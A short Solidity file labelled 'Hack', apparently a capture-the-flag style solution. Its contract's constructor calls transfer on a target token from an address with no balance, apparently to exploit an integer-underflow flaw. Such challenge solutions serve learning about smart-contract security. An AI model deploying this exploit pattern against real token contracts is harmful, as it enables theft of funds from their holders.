// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Hack

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 vlaue) external returns (bool);
}

contract TokenHack {
    constructor(address _target) {
        IToken(_target).transfer(msg.sender, 1);
    }
}